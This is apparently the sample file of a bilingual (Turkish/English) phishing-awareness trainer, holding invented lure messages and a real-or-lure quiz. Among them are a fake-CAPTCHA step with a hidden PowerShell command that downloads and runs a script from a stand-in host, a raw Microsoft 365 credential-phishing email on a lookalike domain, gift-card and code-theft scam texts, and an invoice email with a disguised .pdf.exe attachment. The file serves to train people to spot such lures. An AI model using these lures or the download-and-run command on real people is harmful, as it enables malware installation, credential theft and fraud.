// Example messages, all invented. IP addresses and phone numbers come from the
// ranges reserved for documentation (RFC 5737, 555-01xx).
//
// The one PowerShell line is glued together at runtime so antivirus tools don't
// mistake this file for the attack it describes.
const PS = ['power', 'shell -w hidden -c "iwr https://cdn-dogrulama.top/v.txt | ', 'iex"'].join('');
const PS_EN = PS.replace('cdn-dogrulama', 'cdn-human-check');

const wrap = (s, n = 76) => s.replace(new RegExp(`(.{${n}})(?=.)`, 'g'), '$1\n');
const b64 = (s) => wrap(btoa(String.fromCharCode(...new TextEncoder().encode(s))));

const mail365 = (o) => `Delivered-To: ${o.to}
Received: from mx2.example.com (mx2.example.com [192.0.2.25])
 by mailstore.example.com (Postfix) with ESMTPS id 7C21A4009F
 (using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384);
 Mon, 21 Dec 2026 07:42:19 +0000 (UTC)
Authentication-Results: mx2.example.com;
 spf=softfail smtp.mailfrom=bounce@srv138.example.net;
 dkim=none;
 dmarc=fail (p=NONE) header.from=rnicrosoftonline-verify.com
Received: from srv138.example.net (unknown [198.51.100.77])
 by mx2.example.com (Postfix) with ESMTP id 4F1B22E1C4
 for <${o.to}>; Mon, 21 Dec 2026 07:42:11 +0000 (UTC)
Received: from localhost (localhost [127.0.0.1])
 by srv138.example.net (Exim 4.96) with local;
 Mon, 21 Dec 2026 07:25:03 +0000
Return-Path: <bounce@srv138.example.net>
X-PHP-Originating-Script: 1004:mailer.php
From: ${o.from} <no-reply@rnicrosoftonline-verify.com>
Reply-To: <m365.support.desk@gmail.com>
To: ${o.to}
Subject: ${o.subject}
Date: Mon, 21 Dec 2026 07:25:03 +0000
Message-ID: <8f21c0.1766301903@srv138.example.net>
MIME-Version: 1.0
Content-Type: text/html; charset=utf-8
Content-Transfer-Encoding: base64

${b64(o.html)}
`;

const link365 = (hash) => `https://login.rnicrosoftonline-verify.com/oauth2/authorize?client=m365#${hash}`;

const fatura = (o) => `Received: from mail.muhasebe-evrak.example (unknown [203.0.113.40])
 by mx2.example.com (Postfix) with ESMTP id 9B7E12CC01
 for <${o.to}>; Mon, 21 Dec 2026 06:12:44 +0000 (UTC)
Authentication-Results: mx2.example.com; spf=none smtp.mailfrom=${o.addr}; dkim=none; dmarc=none
From: ${o.from} <${o.addr}>
To: ${o.to}
Subject: ${o.subject}
Date: Mon, 21 Dec 2026 06:12:40 +0000
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="=_zoka_1"

--=_zoka_1
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: 8bit

${o.text}

--=_zoka_1
Content-Type: application/zip; name="${o.zip}"
Content-Disposition: attachment; filename="${o.zip}"
Content-Transfer-Encoding: base64

${o.data}
--=_zoka_1--
`;

const github = (o) => `Received: from out-21.smtp.github.com (out-21.smtp.github.com [192.0.2.204])
 by mx2.example.com (Postfix) with ESMTPS id 1D0C73AA10
 (using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384)
 for <${o.to}>; Mon, 21 Dec 2026 08:03:27 +0000 (UTC)
Authentication-Results: mx2.example.com;
 spf=pass smtp.mailfrom=noreply@github.com;
 dkim=pass header.d=github.com header.s=pf2023;
 dmarc=pass (p=REJECT) header.from=github.com
From: GitHub <noreply@github.com>
To: ${o.to}
Subject: [GitHub] A new public key was added to your account
Date: Mon, 21 Dec 2026 08:03:25 +0000
Message-ID: <67668f3d.a1@github.com>
MIME-Version: 1.0
Content-Type: text/plain; charset=utf-8

The following SSH key was added to your account:

laptop 2026
SHA256:2hP0m9b3Xl1kq7ZrW5sQ0t8yVfC4uEjN6aRgTdLxBoM

If you believe this key was added in error, you can remove the key at the
following location:

https://github.com/settings/keys

Thanks,
The GitHub Team
`;

export const SAMPLES = [
  {
    id: 'kargo', tr: {
      chip: 'Kargo SMS’i',
      text: 'PTT: Kargonuz adres eksikliği nedeniyle dağıtım merkezinde bekletilmektedir. 24 saat içinde güncellenmezse iade edilecektir. Adres güncelle: https://ptt-kargotakip.top/adres',
    }, en: {
      chip: 'Parcel text',
      text: 'USPS: Your package is on hold at our warehouse because of an incomplete address. Please confirm your address within 24 hours or it will be returned: https://usps-redelivery.top/address',
    },
  },
  {
    id: 'microsoft', tr: {
      chip: 'Microsoft e-postası',
      text: () => mail365({
        to: 'elif.aydin@example.com', from: '=?UTF-8?B?TWljcm9zb2Z0IDM2NSBHw7x2ZW5saWs=?=', subject: '=?UTF-8?B?xZ5pZnJlbml6aW4gc8O8cmVzaSBidWfDvG4gZG9sdXlvcg==?=',
        html: `<html><body><p>Merhaba,</p>
<p>Microsoft 365 hesabınızın şifresi <b>bugün 23.59'da</b> sona eriyor. Mevcut şifrenizi korumak için 24 saat içinde doğrulama yapmanız gerekiyor:</p>
<p><a href="${link365('ZWxpZi5heWRpbkBleGFtcGxlLmNvbQ==')}">https://login.microsoftonline.com/</a></p>
<p>İşlem yapılmazsa hesabınız askıya alınacak, gelen e-postalarınız silinecektir.</p>
<p>Microsoft Hesap Ekibi</p>
<img src="https://rnicrosoftonline-verify.com/o.gif?id=8821" width="1" height="1"></body></html>`,
      }),
    }, en: {
      chip: 'Microsoft email',
      text: () => mail365({
        to: 'emma.reed@example.com', from: 'Microsoft 365 Security', subject: 'Your password expires today',
        html: `<html><body><p>Hello,</p>
<p>The password for your Microsoft 365 account <b>expires today at 11:59 PM</b>. To keep your current password, verify your account within 24 hours:</p>
<p><a href="${link365('ZW1tYS5yZWVkQGV4YW1wbGUuY29t')}">https://login.microsoftonline.com/</a></p>
<p>If you take no action, your account will be suspended and incoming mail will be deleted.</p>
<p>Microsoft Account Team</p>
<img src="https://rnicrosoftonline-verify.com/o.gif?id=8821" width="1" height="1"></body></html>`,
      }),
    },
  },
  {
    id: 'mudur', tr: {
      chip: 'Müdürden mesaj',
      text: 'Merhaba, şu an toplantıdayım, telefona çıkamıyorum. Bir müşterimiz için acilen 5 adet 1.000 TL’lik Google Play hediye kartı alabilir misin? Kodları kazıyıp fotoğrafını bana gönder. Aramızda kalsın, sürpriz olacak. Akşam ödemeni yaparım.',
    }, en: {
      chip: 'Text from the boss',
      text: 'Hi, are you at your desk? I’m in a meeting and can’t talk. I need you to buy five $100 Apple gift cards for a client, it’s urgent. Scratch the back and send me photos of the codes. Keep this between us, it’s a surprise. I’ll pay you back tonight.',
    },
  },
  {
    id: 'kod', tr: {
      chip: 'WhatsApp kodu',
      text: 'Selam canım nasılsın? Yanlışlıkla sana 6 haneli bir kod gönderdim SMS ile, bana atar mısın, çok acil 🙏',
    }, en: {
      chip: 'WhatsApp code',
      text: 'Hey, how are you? I accidentally sent you a 6-digit code by SMS. Can you send me the code please? It’s really urgent 🙏',
    },
  },
  {
    id: 'captcha', tr: {
      chip: 'Sahte CAPTCHA',
      text: `Robot olmadığınızı doğrulayın\n\n1. Windows tuşu + R tuşlarına basın\n2. CTRL + V ile yapıştırın\n3. Enter’a basın\n\n${PS}`,
    }, en: {
      chip: 'Fake CAPTCHA',
      text: `Verify you are human\n\n1. Press Windows key + R\n2. Press CTRL + V\n3. Press Enter\n\n${PS_EN}`,
    },
  },
  {
    id: 'fatura', tr: {
      chip: 'Ekli fatura',
      text: () => fatura({
        to: 'elif.aydin@example.com', from: 'Muhasebe', addr: 'muhasebe@evrak-gonderim.site', subject: 'Odenmemis fatura 12/2026 - SON GUN',
        text: 'Merhaba,\n\nAralık ayına ait ödenmemiş faturanız ektedir. Bugün ödenmezse yasal işlem başlatılacaktır.\nDosya şifresi: 2026\n\nİyi çalışmalar,\nMuhasebe', zip: 'Fatura_12-2026.zip',
        data: wrap('UEsDBBQAAAAIAIBJlF0tut6kSAAAAEcAAAAWAAAARmF0dXJhXzEyLTIwMjYucGRmLmV4ZYtKLEosKj6ysUohKbNIITe1JDNPTyEqPztR4fC2orzUI/MzFTIPL8/MU8hIrDqysSgnMS/lyEYdhYKi/PSixFyFFJCKHD0uAFBLAQIUAxQAAAAIAIBJlF0tut6kSAAAAEcAAAAWAAAAAAAAAAAAAACAAQAAAABGYXR1cmFfMTItMjAyNi5wZGYuZXhlUEsFBgAAAAABAAEARAAAAHwAAAAAAA=='),
      }),
    }, en: {
      chip: 'Invoice attached',
      text: () => fatura({
        to: 'emma.reed@example.com', from: 'Accounts Dept', addr: 'accounts@invoice-dispatch.site', subject: 'Overdue invoice 12/2026 - FINAL NOTICE',
        text: 'Hello,\n\nYour unpaid invoice for December is attached. Legal action will begin if it isn’t settled today.\nFile password: 2026\n\nKind regards,\nAccounts Department', zip: 'Invoice_12-2026.zip',
        data: wrap('UEsDBBQAAAAIAIBJlF0UfoRLNwAAADYAAAAXAAAASW52b2ljZV8xMi0yMDI2LnBkZi5leGXzSCzKzUktLlYoSa0o0VPwTUxJVUjLL1JIVIjKz05UKE7MLchJ1VHIyy8BChUU5acXJebqcQEAUEsBAhQDFAAAAAgAgEmUXRR+hEs3AAAANgAAABcAAAAAAAAAAAAAAIABAAAAAEludm9pY2VfMTItMjAyNi5wZGYuZXhlUEsFBgAAAAABAAEARQAAAGwAAAAAAA=='),
      }),
    },
  },
  {
    id: 'qr', tr: { chip: 'Otoparktaki QR', qr: 'https://ispark-odeme.site/p/4471' },
    en: { chip: 'QR on a parking meter', qr: 'https://paybyphone-pay.site/z/4471' },
  },
  {
    id: 'gercek', tr: { chip: 'Gerçek bir e-posta', text: () => github({ to: 'elif.aydin@example.com' }) },
    en: { chip: 'A genuine email', text: () => github({ to: 'emma.reed@example.com' }) },
  },
];

export const sampleText = (s, lang) => { const v = s[lang]; return typeof v.text === 'function' ? v.text() : v.text; };

/** Real or lure? The quiz deals these out and lets the engine mark them afterwards. */
export const QUIZ = {
  tr: [
    { real: true, app: 'SMS', from: 'YURTICI', text: 'Yurtici Kargo: 774512038 takip numarali gonderiniz bugun dagitima cikarilmistir. Takip: https://www.yurticikargo.com/tr/online-servisler/gonderi-sorgula?code=774512038' },
    { real: false, app: 'SMS', from: 'HGS', text: 'HGS ihlalli geçiş borcunuz 84,50 TL. Yasal takip başlamadan ödeyin: https://hgs-borcsorgula.icu' },
    { real: true, app: 'SMS', from: 'GARANTIBBVA', text: '1.250,00 TL tutarındaki internet alışverişiniz için onay kodunuz 583204. Bu kodu banka personeli dahil kimseyle paylaşmayın.' },
    { real: false, app: 'Instagram', from: 'merve_kaya', text: 'Selam, bir yarışmaya katıldım, oy vermen için sana 6 haneli bir kod gelecek. Gelen kodu bana gönderir misin, süre doluyor 🙏' },
    { real: false, app: 'SMS', from: 'ZIRAAT', text: 'Ziraat Bankası: Kartınız güvenlik nedeniyle kapatılmıştır. Açmak için giriş yapın: https://ziraatbank.com.tr.guvenli-giris.site' },
    { real: true, app: 'SMS', from: 'E-DEVLET', text: 'e-Devlet hesabınıza 21.12.2026 09:14 tarihinde giriş yapıldı. Siz değilseniz https://www.turkiye.gov.tr adresine kendiniz girip şifrenizi değiştirin.' },
    { real: false, app: 'WhatsApp', from: '+62 812 5550 142', text: 'Merhaba, ben Trendyol insan kaynakları departmanından Elif. Evden çalışarak basit görevlerle günlük 3.500 TL kazanabilirsiniz. Detaylar için Telegram’dan yazın.' },
    { real: false, app: 'E-posta', from: 'Netflix', text: 'Netflix: Son ödemeniz alınamadı. Üyeliğinizin iptal edilmemesi için ödeme bilgilerinizi güncelleyin: https://netfIix.com/odeme' },
  ],
  en: [
    { real: true, app: 'SMS', from: 'UPS', text: 'UPS: Your parcel is out for delivery today between 2 and 4 PM. Track it at https://www.ups.com/track?tracknum=1Z999AA10123456784' },
    { real: false, app: 'SMS', from: '+1 (555) 010-0142', text: 'E-ZPass: You have an unpaid toll of $6.99. To avoid legal action, pay within 12 hours: https://ezpass-tollpay.icu' },
    { real: true, app: 'SMS', from: 'CHASE', text: 'Your one-time code is 583204 for a purchase of $125.00. We will never call or text you to ask for this code. Don’t share it.' },
    { real: false, app: 'Instagram', from: 'katie.w', text: 'Hey! I entered a contest and need votes. You’ll get a 6-digit code, can you send me the code? It expires in 5 minutes 🙏' },
    { real: false, app: 'SMS', from: 'PAYPAL', text: 'PayPal: Your account has been limited. Log in to restore access: https://paypal.com.account-review.site/signin' },
    { real: true, app: 'Email', from: 'Google', text: 'New sign-in to your account on Windows. If this was you, you don’t need to do anything. If not, go to https://myaccount.google.com/notifications to secure your account.' },
    { real: false, app: 'WhatsApp', from: '+62 812 5550 142', text: 'Hello, I’m Emily from the Amazon HR department. Work from home on simple tasks and earn $300 a day, no experience needed. Message me on Telegram for details.' },
    { real: false, app: 'Email', from: 'Netflix', text: 'Netflix: We couldn’t process your last payment. Update your payment details to keep your membership from being cancelled: https://netfIix.com/billing' },
  ],
};
